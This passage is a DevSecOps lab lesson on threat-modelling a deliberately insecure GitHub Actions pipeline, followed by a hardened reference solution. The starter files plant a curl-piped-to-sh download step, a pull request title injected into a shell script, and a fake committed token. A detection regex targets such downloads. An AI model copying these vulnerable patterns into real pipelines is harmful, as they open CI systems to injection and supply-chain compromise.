<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Hand in</span><span class="lz-d">Model, evidence, what is still open.</span></div></div>
<div class="callout danger"><p><strong>Safety.</strong> Everything happens in a throwaway folder with a fake token. The deploy script only prints commands. Do not push this history to GitHub, do not put a real key in it, and only test systems you own or have written permission to test.</p></div>
<h3>Starter code: the weak pipeline</h3>
<p>Create a folder, install the one library, and type the files below with exactly these names. The <code>loi-giai/</code> (solution) folder comes at the end; do not create it yet.</p>
<pre><code class="language-bash">mkdir dso02 &amp;&amp; cd dso02
npm init -y
npm install js-yaml@4.2.0
mkdir khoi-dau loi-giai</code></pre>
<pre><code class="language-text">dso02/
  khoi-dau/   release.yml  deploy.sh  threat-model.yml
  loi-giai/   release.yml  deploy.sh  threat-model.yml
  01-dung-kho.mjs  02-soat-nen.mjs  03-soat-ong.mjs
  04-cham-mo-hinh.mjs  05-sua.mjs  06-canary.mjs</code></pre>
<p><code>khoi-dau/release.yml</code> — the workflow (the YAML file that tells GitHub Actions what to run). Before reading on, count how many things worry you.</p>
<pre><code class="language-yaml">name: release
on:
  pull_request:
  push:
    branches: [main]

permissions: write-all

env:
  DEPLOY_KEY: &#36;{{ secrets.DEPLOY_KEY }}

jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - name: Greet
        run: echo "Building PR &#36;{{ github.event.pull_request.title }}"
      - name: Install helper
        run: curl -sSL https://example.invalid/install.sh | sh
      - run: node --test

  deploy:
    runs-on: ubuntu-24.04
    if: github.ref == 'refs/heads/main'
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh</code></pre>
<p><code>khoi-dau/deploy.sh</code> — a dry run (it prints, it does not act):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# DRY RUN: this script only prints commands, it never calls Docker
APP_DIR=&#36;{1:-/srv/labflow}
IMAGE=ghcr.io/example-org/labflow-api:latest

cd $APP_DIR
echo "docker pull $IMAGE"
echo "docker compose up -d"</code></pre>
<p><code>khoi-dau/threat-model.yml</code> — your starting template. The keys are in English; the values are Vietnamese text you replace with your own.</p>
<pre><code class="language-yaml"># Threat model of the PIPELINE. Complete it: &gt;= 3 assets, &gt;= 5 links, &gt;= 6 threats.
project: LabFlow
assets:
  - { id: A1, name: Dữ liệu đặt phòng và tài khoản sinh viên }
links:
  - id: L1
    name: Laptop thành viên và commit
    who_can_change: [từng thành viên]
    secrets: [tệp .env ở máy]
threats:
  - id: T1
    link: L1
    what: Bí mật bị commit vào lịch sử Git
    likelihood: 3        # 1 rare .. 3 likely
    impact: 3            # 1 minor .. 3 severe
    control: ""
    proof: ""
    owner: ""
    status: open         # open | closed | accepted</code></pre>
<p><code>01-dung-kho.mjs</code> builds the repository. It makes a token-shaped fake string while running, commits it, then “removes” it.</p>
<pre><code class="language-javascript">// Builds a FAKE LabFlow repo in tmp/dso02-labflow: a deliberately weak pipeline + a "deleted" fake token.
import fs from 'node:fs';
import crypto from 'node:crypto';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const here = import.meta.dirname;
const repo = path.resolve('tmp/dso02-labflow');
fs.rmSync(repo, { recursive: true, force: true });

const put = (file, text) =&gt; {
  fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
  fs.writeFileSync(path.join(repo, file), text);
};
const copy = (from, to) =&gt; put(to, fs.readFileSync(path.join(here, 'khoi-dau', from), 'utf8'));
const git = (...args) =&gt; execFileSync('git', ['-c', 'user.name=Lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', ...args], { cwd: repo, encoding: 'utf8' });

fs.mkdirSync(repo, { recursive: true });
git('init', '-q', '-b', 'main');

copy('release.yml', '.github/workflows/release.yml');
copy('deploy.sh', 'scripts/deploy.sh');
fs.chmodSync(path.join(repo, 'scripts/deploy.sh'), 0o755);
copy('threat-model.yml', 'docs/threat-model.yml');

// A FAKE token assembled AT RUN TIME: no token-looking string is stored in this file
const abc = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
const fake = 'gh' + 'p_' + Array.from({ length: 36 }, () =&gt; abc[crypto.randomInt(abc.length)]).join('');
put('config/notify.env', &#96;NOTIFY_TOKEN=&#36;{fake}&#92;n&#96;);
git('add', '-A');
git('commit', '-q', '-m', 'init labflow pipeline');

fs.rmSync(path.join(repo, 'config/notify.env'));
git('add', '-A');
git('commit', '-q', '-m', 'remove token');

console.log('repo: tmp/dso02-labflow');
console.log('commits:', git('rev-list', '--count', 'HEAD').trim());
console.log('tracked files:');
for (const f of git('ls-files').trim().split('&#92;n')) console.log('  ' + f);</code></pre>
<pre><code class="language-bash">node 01-dung-kho.mjs</code></pre>
<div class="out">repo: tmp/dso02-labflow
commits: 2
tracked files:
  .github/workflows/release.yml
  docs/threat-model.yml
  scripts/deploy.sh</div>
<div class="callout warn"><p><strong>Careful:</strong> every run of <code>01-dung-kho.mjs</code> deletes <code>tmp/dso02-labflow</code> and builds it again, including any edits you made there. Keep your saved outputs in <code>dso02/</code>, and copy your fixes somewhere safe before rebuilding.</p></div>
<h4>Baseline: three real tools</h4>
<p>A <strong>baseline</strong> is the measurement before you change anything, like weighing yourself before starting a diet. Without it you cannot show that you improved something.</p>
<pre><code class="language-javascript">// Baseline: run THREE REAL tools on the repo and record the result before changing anything.
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const run = (cmd, args) =&gt; {
  const r = spawnSync(cmd, args, { cwd: repo, encoding: 'utf8' });
  if (r.error) { console.log(&#96;&#36;{cmd}: MISSING (&#36;{r.error.code})&#96;); process.exit(2); }
  return r;
};

console.log('== gitleaks (full history)');
const g = run('gitleaks', ['git', '--redact', '--no-banner', '-l', 'error', '-f', 'json', '-r', '-', '.']);
for (const f of JSON.parse(g.stdout || '[]'))
  console.log(&#96;  &#36;{f.RuleID}  &#36;{f.File}:&#36;{f.StartLine}  commit &#36;{f.Commit.slice(0, 7)}  &#36;{f.Secret}&#96;);
console.log('exit code:', g.status);

console.log('== actionlint');
const a = run('actionlint', ['-no-color', '-oneline', '.github/workflows/release.yml']);
process.stdout.write(a.stdout);
console.log('exit code:', a.status);

console.log('== shellcheck');
const s = run('shellcheck', ['-f', 'gcc', 'scripts/deploy.sh']);
process.stdout.write(s.stdout);
console.log('exit code:', s.status);</code></pre>
<pre><code class="language-bash">node 02-soat-nen.mjs</code></pre>
<div class="out">== gitleaks (full history)
  github-pat  config/notify.env:1  commit 1ab669b  REDACTED
exit code: 1
== actionlint
.github/workflows/release.yml:18:36: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
exit code: 1
== shellcheck
scripts/deploy.sh:6:1: warning: Use 'cd ... || exit' or 'cd ... || return' in case cd fails. [SC2164]
scripts/deploy.sh:6:4: note: Double quote to prevent globbing and word splitting. [SC2086]
exit code: 1</div>
<p>To keep a copy for requirement 1, add <code>&gt; baseline-tools.txt</code> after the command.</p>
<p>Line by line. gitleaks reads the whole history and finds the “deleted” token (<code>REDACTED</code> means the value is hidden). actionlint says one thing: the pull request title is pasted into a shell script, so a title can become a command. ShellCheck says <code>cd</code> may fail unnoticed and a variable is unquoted. The lines starting with <code>==</code> and <code>exit code:</code> are printed by our script, not by the tools.</p>
<p>How bad is that title? It depends on what the job holds. GitHub’s documentation says a pull request from a <strong>fork</strong> (someone’s copy of the repository) gets no secrets except a read-only <code>GITHUB_TOKEN</code>. That exception is about forks: a branch inside the same repository is not covered by it. Either way, the injected command still runs on your runner.</p>
<h4>What the tools did not say</h4>
<p>You probably counted more than one problem in the YAML. actionlint checks that a workflow is correct and flags some dangerous expressions; it is not a hardening auditor. So the lab gives you a small checker of its own. It is a teaching simulation with six rules, P1 to P6.</p>
<table><thead><tr><th>Rule</th><th>It looks for</th><th>Why it matters</th></tr></thead><tbody><tr><td>P1</td><td>permissions: write-all, or none declared</td><td>The job token can write far more than it needs</td></tr>
<tr><td>P2</td><td>uses: without a 40-character commit SHA</td><td>A tag is a pointer somebody can move</td></tr>
<tr><td>P3</td><td>curl or wget piped into sh</td><td>You run whatever the server returns today</td></tr>
<tr><td>P4</td><td>a deploy/release/publish job without needs:</td><td>It does not wait for tests</td></tr>
<tr><td>P5</td><td>a secret in workflow-level or job-level env:</td><td>Every step can read it, including third-party ones</td></tr>
<tr><td>P6</td><td>image tag :latest in the deploy script</td><td>You cannot say which build is running</td></tr></tbody></table>
<pre><code class="language-javascript">// A HOME-MADE checker for what those three tools do not say. Needs: npm install js-yaml@4.2.0
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const read = (f) =&gt; fs.readFileSync(path.join(repo, f), 'utf8');
const wf = yaml.load(read('.github/workflows/release.yml'));
const found = [];
const add = (rule, where, why) =&gt; found.push(&#96;&#36;{rule}  &#36;{where.padEnd(18)} &#36;{why}&#96;);
const hasSecret = (env) =&gt; Object.values(env ?? {}).some((v) =&gt; String(v).includes('secrets.'));

if (wf.permissions === 'write-all') add('P1', 'workflow', 'permissions: write-all');
if (hasSecret(wf.env)) add('P5', 'workflow env', 'secret visible to EVERY step of every job');

for (const [name, job] of Object.entries(wf.jobs)) {
  if (!wf.permissions &amp;&amp; !job.permissions) add('P1', name, 'permissions not declared');
  if (job.permissions === 'write-all') add('P1', name, 'permissions: write-all');
  if (hasSecret(job.env)) add('P5', name, 'secret visible to every step of this job');
  if (/deploy|release|publish/.test(name) &amp;&amp; !job.needs) add('P4', name, 'ships without needs:');
  for (const step of job.steps ?? []) {
    const u = step.uses;
    if (u &amp;&amp; !u.startsWith('./') &amp;&amp; !/@[0-9a-f]{40}$/.test(u)) add('P2', name, &#96;not pinned to SHA: &#36;{u}&#96;);
    if (/(curl|wget)[^&#92;n|]*&#92;|&#92;s*(sudo&#92;s+)?(ba)?sh&#92;b/.test(step.run ?? '')) add('P3', name, 'downloads and runs a script');
  }
}
if (/:latest&#92;b/.test(read('scripts/deploy.sh'))) add('P6', 'scripts/deploy.sh', 'moving image tag :latest');

console.log('MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"');
for (const line of found) console.log(line);
console.log(&#96;findings: &#36;{found.length}&#96;);
process.exitCode = found.length ? 1 : 0;</code></pre>
<pre><code class="language-bash">node 03-soat-ong.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"
P1  workflow           permissions: write-all
P5  workflow env       secret visible to EVERY step of every job
P2  test               not pinned to SHA: actions/checkout@v7
P3  test               downloads and runs a script
P4  deploy             ships without needs:
P2  deploy             not pinned to SHA: actions/checkout@v7
P6  scripts/deploy.sh  moving image tag :latest
findings: 7</div>
<p>The first output line says what this is: a simulation, not zizmor or OpenSSF Scorecard (two real tools that audit workflows and repositories). It keeps six rules and ignores almost everything else. The script exits with code 1 when it finds something, so a pipeline could use it as a gate.</p>
<h4>The model grader</h4>
<pre><code class="language-javascript">// A HOME-MADE grader for threat-model.yml: it checks the FORM only, not whether the model is true.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const today = process.argv[3] ?? new Date().toISOString().slice(0, 10);
const m = yaml.load(fs.readFileSync(path.join(repo, 'docs/threat-model.yml'), 'utf8'), { schema: yaml.JSON_SCHEMA });
const errors = [];
const need = (ok, msg) =&gt; { if (!ok) errors.push(msg); };
const assets = m.assets ?? [], links = m.links ?? [], threats = m.threats ?? [];

need(assets.length &gt;= 3, &#96;assets: &#36;{assets.length}, need &gt;= 3&#96;);
need(links.length &gt;= 5, &#96;links: &#36;{links.length}, need &gt;= 5&#96;);
need(threats.length &gt;= 6, &#96;threats: &#36;{threats.length}, need &gt;= 6&#96;);
for (const l of links) {
  need(l.who_can_change?.length &gt; 0, &#96;&#36;{l.id}: who_can_change is empty&#96;);
  need(Array.isArray(l.secrets), &#96;&#36;{l.id}: secrets must be a list ([] if none)&#96;);
  need(threats.some((t) =&gt; t.link === l.id), &#96;&#36;{l.id}: no threat looks at this link&#96;);
}
for (const t of threats) {
  need(links.some((l) =&gt; l.id === t.link), &#96;&#36;{t.id}: unknown link &#36;{t.link}&#96;);
  need([1, 2, 3].includes(t.likelihood) &amp;&amp; [1, 2, 3].includes(t.impact), &#96;&#36;{t.id}: likelihood/impact must be 1..3&#96;);
  for (const k of ['what', 'control', 'proof', 'owner']) need(t[k], &#96;&#36;{t.id}: &#36;{k} is empty&#96;);
  need(['open', 'closed', 'accepted'].includes(t.status), &#96;&#36;{t.id}: bad status&#96;);
  if (t.status === 'closed') need(t.evidence &amp;&amp; fs.existsSync(path.join(repo, t.evidence)), &#96;&#36;{t.id}: closed but evidence file is missing&#96;);
  if (t.status === 'accepted') need(t.approved_by &amp;&amp; /^&#92;d{4}-&#92;d{2}-&#92;d{2}$/.test(t.expires ?? '') &amp;&amp; t.expires &gt;= today, &#96;&#36;{t.id}: accepted needs approved_by and a future expires&#96;);
}
const ranked = [...threats].sort((a, b) =&gt; b.likelihood * b.impact - a.likelihood * a.impact);
for (const t of ranked) need(t.likelihood * t.impact &lt; 6 || t.status !== 'open', &#96;&#36;{t.id}: score &gt;= 6 is still open&#96;);

console.log('score  id   link  status    what');
for (const t of ranked) console.log(&#96;&#36;{String(t.likelihood * t.impact).padStart(5)}  &#36;{t.id.padEnd(3)}  &#36;{t.link.padEnd(4)}  &#36;{t.status.padEnd(8)}  &#36;{t.what}&#96;);
for (const e of errors) console.log('x ' + e);
console.log(errors.length ? &#96;MODEL: NOT READY (&#36;{errors.length} problems)&#96; : 'MODEL: FORM OK');
process.exitCode = errors.length ? 1 : 0;</code></pre>
<p>Look at the line for <code>accepted</code>. It checks the <em>shape</em> of the date before comparing it. Comparing alone is not enough: in JavaScript, <code>String(undefined) &gt;= "2026-12-08"</code> is <code>true</code>, because the letter <code>u</code> sorts after the digit <code>2</code>. An exception with no end date would pass.</p>
<p>The last argument fixes “today”, so your result matches this page even if you study later.</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    open      Bí mật bị commit vào lịch sử Git
x assets: 1, need &gt;= 3
x links: 1, need &gt;= 5
x threats: 1, need &gt;= 6
x T1: control is empty
x T1: proof is empty
x T1: owner is empty
x T1: score &gt;= 6 is still open
MODEL: NOT READY (7 problems)</div>
<p>What if you fill in six meaningless rows? The grader still says the form is fine: it can see that a field is filled, not that the sentence is true. A human review is still needed.</p>
<p>Red is expected: the template has one threat and nothing to stop it. Your job is to turn this into <code>MODEL: FORM OK</code> with content you can defend aloud.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — “deploy needs test, so deploy is safe”.</strong> The starter repository has no test file at all. On the authoring machine, <code>node --test</code> in an empty folder reports zero tests and still succeeds:</p></div>
<div class="out">ℹ tests 0
ℹ suites 0
ℹ pass 0
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 5.20775
exit code: 0</div>
<p><code>needs:</code> only means “wait for that job to succeed”. A job that checks nothing always succeeds.</p>
<h3>Hints in three levels</h3>
<p>Try for at least twenty minutes before level 1. Read one level, close the page, work, and only then read the next.</p>
<h4>Level 1 — where to look</h4>
<ul><li>For each job ask: if one step turned hostile, what could it read and write?</li>
<li>For each line that fetches something from outside ask: who decides its content tomorrow?</li>
<li>For the model: start from the assets and walk backwards to the people who can reach them.</li></ul>
<h4>Level 2 — which tool of the trade</h4>
<ul><li><code>permissions:</code> at the top with read only; add more per job only when a step fails without it.</li>
<li>Untrusted text goes into <code>env:</code>, and the script reads it as a quoted shell variable.</li>
<li>Move the secret from the top <code>env:</code> down to the single step that needs it.</li>
<li>Deploy the commit that was tested: pass its id to the script.</li></ul>
<h4>Level 3 — almost the answer</h4>
<ul><li>The action <code>actions/checkout</code> v7.0.1 is commit <code>3d3c42e5aac5ba805825da76410c181273ba90b1</code>; write the version in a comment beside it. Check it yourself on the action’s release page.</li>
<li><code>deploy</code> needs <code>needs: [test]</code>, runs only on a push to main, and the helper download can simply be deleted: nothing uses it.</li>
<li>In bash start with <code>set -euo pipefail</code> and require the argument with <code>&#36;{1:?message}</code>.</li></ul>
<h3>Marking rubric (10 points)</h3>
<table><thead><tr><th>Criterion</th><th>Full marks when</th><th>Points</th></tr></thead><tbody><tr><td>Baseline</td><td>Output of the three tools and the checker saved before any edit</td><td>1</td></tr>
<tr><td>Pipeline drawing</td><td>At least 5 links, each with who can change it and its secrets</td><td>2</td></tr>
<tr><td>Threats</td><td>Concrete sentences, defensible scores, control, proof, owner</td><td>2</td></tr>
<tr><td>Fixes</td><td>actionlint, shellcheck and checker silent, and you can explain every changed line</td><td>2</td></tr>
<tr><td>Rotation plan</td><td>Revoke first; history cleanup after; named person informed</td><td>1</td></tr>
<tr><td>Canary</td><td>At least 5 planted flaws and the blind spots written down</td><td>1</td></tr>
<tr><td>Honesty</td><td>Unproven items are open or accepted with a date, never “closed”</td><td>1</td></tr></tbody></table>
<p>Passing: 7 points or more. Automatic zero: a real secret in the lab, or testing a system you may not test.</p>
<h3>🚀 Extra challenges</h3>
<ol><li>Extend the checker so it catches “download, then run” written as two commands. Add a canary that proves it, and one harmless download that must not be flagged (a <strong>false positive</strong> is a smoke alarm triggered by toast).</li>
<li>Rule P4 trusts the job name. Replace it with something harder to dodge, for example any job that reads a deploy secret or declares an <code>environment:</code> must have <code>needs:</code>.</li>
<li>Add rule P7 for <code>pull_request_target</code> combined with a checkout of the pull request’s code. Read <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">GitHub Actions 14.2</a> first.</li>
<li>Make the checker read every file in <code>.github/workflows/</code> instead of one fixed name.</li></ol>
<h3>🛠 Project milestone 0: the threat model of your own pipeline</h3>
<p>Take the topic you registered in <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">lesson 0.8</a> (the course sample is “A safe pipeline for LabFlow”). Describe the pipeline you <em>really</em> have today, not the one you wish for. “I copy files by hand over SSH” is a valid link and usually an interesting one.</p>
<table><thead><tr><th>Topic</th><th>Look especially at</th></tr></thead><tbody><tr><td>LabFlow</td><td>IoT device keys and the AI assistant’s API key: where do they live in the pipeline?</td></tr>
<tr><td>Express + Prisma shop API</td><td>Who can run a database migration, and from where</td></tr>
<tr><td>SWP391 team project</td><td>Who in the team can push to main; shared .env files</td></tr>
<tr><td>Spring Boot library or clinic service</td><td>Maven/Gradle plugins and wrapper files that run during the build</td></tr>
<tr><td>MMA301 mobile backend</td><td>App signing keys and push-notification keys</td></tr>
<tr><td>Blog on a VPS</td><td>SSH access and the manual steps</td></tr>
<tr><td>Your own choice</td><td>Needs a Git repository, one dependency, and something that runs</td></tr></tbody></table>
<p>Hand in, inside your repository:</p>
<ul><li><code>docs/threat-model.yml</code> that passes <code>node 04-cham-mo-hinh.mjs &lt;path to your repo&gt;</code>.</li>
<li><code>docs/pipeline.md</code>: the links in order, in words or a drawing.</li>
<li><code>evidence/</code>: baseline output, including the gitleaks run on your own history (command below).</li></ul>
<pre><code class="language-bash">mkdir -p evidence
gitleaks git --redact -v --no-color . &gt; evidence/gitleaks.txt</code></pre>
<p><code>-v</code> writes each finding (rule, file, line, commit) into the file; without it the file does not say what was found or where. <code>--redact</code> hides the secret value, and <code>--no-color</code> keeps colour codes out. Exit code 1 means something was found. The verbose output also has <code>Author:</code> and <code>Email:</code> lines: delete them before committing.</p>
<p>The checker 03 reads <code>.github/workflows/release.yml</code> and <code>scripts/deploy.sh</code>. If your file names differ, change those two strings. Without GitHub Actions, skip it and answer P1–P6 by hand. Read the evidence files before committing: they must contain no secret and no personal data.</p>
<div class="callout ok"><p><strong>Done when:</strong> the grader prints <code>MODEL: FORM OK</code>, every link has at least one threat, every closed threat points to a file that exists, and you can explain your highest-scoring threat to a friend in one minute. If gitleaks finds a real secret, revoke it before doing anything else.</p></div>
<p>This file is not finished forever. Every later chapter closes some rows, and <a href="/courses/devsecops/learn?lessonSlug=dso-11-1-thiet-ke">lesson 11.1</a> comes back to it for the final design.</p>
<h3>How it is done at work</h3>
<p>In your first week as a DevOps intern, a threat model is more likely something you are asked to help fill in than something you lead. Teams differ; these are common habits, not rules.</p>
<table><thead><tr><th>Habit</th><th>What it means</th><th>What an intern can do</th></tr></thead><tbody><tr><td>Security champion</td><td>One developer is the first contact for security</td><td>Ask them to review your list</td></tr>
<tr><td>Block little, warn more</td><td>Only serious, new problems block a merge</td><td>Report old findings as a list with owners</td></tr>
<tr><td>Expiring exceptions</td><td>Approver, reason, expiry date</td><td>Never add an ignore line on your own</td></tr>
<tr><td>Patch deadlines (SLA)</td><td>The team or the client sets the numbers</td><td>Ask where they are written</td></tr>
<tr><td>Client checklist</td><td>Outsourcing projects may have to meet the client’s security list, and audits such as ISO 27001 or SOC 2 ask for evidence</td><td>Keep tool output per release</td></tr>
<tr><td>Hardened pipeline</td><td>Minimal permissions, pinned actions, fresh runner per job, short-lived credentials through OIDC (the job proves its identity instead of storing a key), SBOM and signature with releases</td><td>Learn to read it before changing it</td></tr></tbody></table>
<p>With Jenkins, GitLab or Azure DevOps the four questions are the same; only the file and the words change. Ask early: who can edit the pipeline definition, where are secrets stored, who updates the CI server?</p>
<h3>cuongthai.com: the same questions on a real, small system</h3>
<p>Today: images are built on the home machine and pushed to GHCR (GitHub’s image registry), a VPS (rented virtual server) pulls and swaps containers through <code>deploy-nha.sh</code>, GitHub Actions runs lint and type checks plus a weekly disk cleanup, and secrets sit in an <code>.env</code> file on the VPS. Two real episodes look like rows of a threat model, although neither was an attack:</p>
<table><thead><tr><th>What happened</th><th>Question it answers late</th><th>Fix</th></tr></thead><tbody><tr><td>03/07/2026: two automatic deploy paths raced after a push to main and the feed returned error 500 because the database schema lagged behind the new image; on 06/07/2026 a race happened again and a container died</td><td>Who or what can trigger a deploy?</td><td>Deploy-on-push removed; one script run by hand, fixed order</td></tr>
<tr><td>23/09/2026: the deploy script pushed HEAD as it was at push time, not the deployed commit, so 26 undeployed commits reached GitHub</td><td>Is what we ship exactly what we checked?</td><td>Fix the commit SHA at the start and push only that SHA</td></tr></tbody></table>
<div class="note-ct"><p>The second one is why the reference <code>deploy.sh</code> takes the commit id as a required argument. For a one-person project a single page of six rows, reread when the pipeline changes, is enough. Diagramming tools, formal methods and a risk register are worth their cost when several people share the deploy rights or a client asks for evidence.</p></div>
<h3>The interviewer will ask</h3>
<h4>Intern/Fresher — “How would you start securing a pipeline you have never seen?”</h4>
<ul><li><strong>Sample answer:</strong> Read it and draw it: links, who can change each, where secrets are. Run a baseline. Then propose the highest risks.</li>
<li><strong>Follow-up “why”:</strong> Why not install scanners first? Without knowing the assets you cannot tell which finding matters.</li>
<li><strong>Common mistake:</strong> Naming five tools and no asset.</li></ul>
<h4>Intern/Fresher — “Why is it dangerous to put &#36;{{ github.event.pull_request.title }} inside run:?”</h4>
<ul><li><strong>Sample answer:</strong> The expression is substituted into the script text before the shell reads it, and the pull request author writes that text.</li>
<li><strong>Follow-up “why”:</strong> Why does an environment variable help? The shell receives the value as data, not as part of the command text.</li>
<li><strong>Common mistake:</strong> “GitHub escapes it automatically.”</li></ul>
<h4>1–2 years — “You pinned every action by SHA. What remains?”</h4>
<ul><li><strong>Sample answer:</strong> The pinned code can still be bad, the action may download things at run time, and pins need updating. Also permissions and secrets per step. GitHub’s secure-use page also describes an actions lockfile; check its current state.</li>
<li><strong>Follow-up “why”:</strong> Why pin at all then? A moved tag no longer changes what you run.</li>
<li><strong>Common mistake:</strong> Treating pinning as the end of the work.</li></ul>
<h4>3+ years — “How do you keep a threat model from rotting?”</h4>
<ul><li><strong>Sample answer:</strong> Keep it in the repository, review it when the pipeline changes, give each row an owner and an expiry, and automate the checkable parts.</li>
<li><strong>Follow-up “why”:</strong> Why is an automatic form check not enough? It cannot tell that a threat is missing.</li>
<li><strong>Common mistake:</strong> A large document written once and never opened.</li></ul>
<h3>✅ Reference solution (read only after finishing)</h3>
<p>Yours may differ and still be right. Compare the reasons, not the wording.</p>
<h4>The workflow</h4>
<p><code>loi-giai/release.yml</code>:</p>
<pre><code class="language-yaml">name: release
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Greet
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: printf 'Building PR %s&#92;n' "$PR_TITLE"
      - run: node --test

  deploy:
    needs: [test]
    if: github.event_name == 'push' &amp;&amp; github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    environment: production
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Deploy the commit that was tested
        env:
          DEPLOY_KEY: &#36;{{ secrets.DEPLOY_KEY }}
        run: ./scripts/deploy.sh "$GITHUB_SHA"</code></pre>
<table><thead><tr><th>Change</th><th>Which threat</th></tr></thead><tbody><tr><td>permissions: contents: read</td><td>The job token can only read the code (T3)</td></tr>
<tr><td>persist-credentials: false</td><td>checkout does not leave the token in the Git config for later steps (T3)</td></tr>
<tr><td>PR title through env:</td><td>Text is data, not code (T2)</td></tr>
<tr><td>Secret on one step only</td><td>In this file, the test job never receives it (T3). Someone who edits the file can change that (T8)</td></tr>
<tr><td>Pinned SHA, helper deleted</td><td>Less outside code that can change (T4)</td></tr>
<tr><td>needs: [test], push to main only</td><td>Deploy waits (T5)</td></tr>
<tr><td>environment: production</td><td>A place to attach approval rules — see the trap below</td></tr></tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Trap — writing <code>environment: production</code> does not create an approval step.</strong> GitHub’s documentation says that referencing an environment that does not exist creates it, with no protection rules or secrets configured. You must add required reviewers in the repository settings; on the Free, Pro and Team plans, required reviewers are available only for public repositories. Details: <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a> and <a href="/courses/devsecops/learn?lessonSlug=dso-8-3-quyen">lesson 8.3</a>.</p></div>
<h4>The deploy script</h4>
<p><code>loi-giai/deploy.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# DRY RUN: this script only prints commands, it never calls Docker
set -euo pipefail

SHA=&#36;{1:?usage: deploy.sh &lt;commit-sha&gt;}
APP_DIR=&#36;{APP_DIR:-/srv/labflow}
IMAGE="ghcr.io/example-org/labflow-api:&#36;{SHA}"

echo "cd &#36;{APP_DIR}"
echo "docker pull &#36;{IMAGE}"
echo "docker compose up -d"</code></pre>
<p>A tag named after the commit says which build you meant, but a registry tag can still be overwritten. An image <strong>digest</strong> (the hash of the image content) and a signature are stronger; that is why T6 stays open until chapter 7.</p>
<h4>The model, the fix script and the evidence</h4>
<p><code>loi-giai/threat-model.yml</code>:</p>
<pre><code class="language-yaml">project: LabFlow
assets:
  - { id: A1, name: Dữ liệu đặt phòng và tài khoản sinh viên }
  - { id: A2, name: Bí mật deploy và token dịch vụ }
  - { id: A3, name: Ảnh container sẽ chạy trên máy chủ }
links:
  - { id: L1, name: Laptop và commit, who_can_change: [từng thành viên], secrets: [tệp .env ở máy] }
  - { id: L2, name: Kho GitHub và pull request, who_can_change: [người có quyền ghi, người mở PR], secrets: [] }
  - { id: L3, name: Workflow và runner, who_can_change: [người sửa được .github/], secrets: [DEPLOY_KEY, GITHUB_TOKEN] }
  - { id: L4, name: Action và script tải về, who_can_change: [chủ action, chủ máy chủ chứa script], secrets: [] }
  - { id: L5, name: Registry chứa ảnh, who_can_change: [ai có token đẩy ảnh], secrets: [token registry] }
  - { id: L6, name: Máy chủ chạy ứng dụng, who_can_change: [người có SSH, job deploy], secrets: [.env trên máy chủ] }
threats:
  - { id: T1, link: L1, what: Token cũ còn trong lịch sử dù đã thu hồi, likelihood: 3, impact: 3,
      control: Đã thu hồi (token giả của lab); CHƯA có quét lịch sử ở CI (chương 2), proof: docs ghi giờ thu hồi,
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }
  - { id: T2, link: L3, what: Tiêu đề PR bị chạy thành lệnh, likelihood: 3, impact: 3,
      control: Đưa qua biến môi trường, proof: actionlint exit 0, owner: Cường,
      status: closed, evidence: evidence/actionlint.txt }
  - { id: T3, link: L3, what: Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi, likelihood: 2, impact: 3,
      control: permissions chỉ đọc và secret đặt ở đúng bước, proof: soát P1 P5, owner: Cường,
      status: closed, evidence: evidence/soat-ong.txt }
  - { id: T4, link: L4, what: Action hoặc script tải về đổi nội dung, likelihood: 2, impact: 3,
      control: Ghim SHA và bỏ curl pipe sh, proof: soát P2 P3, owner: Cường,
      status: closed, evidence: evidence/soat-ong.txt }
  - { id: T5, link: L2, what: Kho chưa có test nên needs chưa chặn được gì, likelihood: 2, impact: 3,
      control: Viết test thật rồi thử một lần đỏ trên GitHub, proof: lượt chạy có deploy bị bỏ qua,
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }
  - { id: T6, link: L5, what: Máy chủ kéo ảnh khác ảnh đã kiểm, likelihood: 1, impact: 3,
      control: Tag theo SHA commit rồi tiến tới digest và chữ ký, proof: kiểm digest trước khi tráo,
      owner: Cường, status: open }
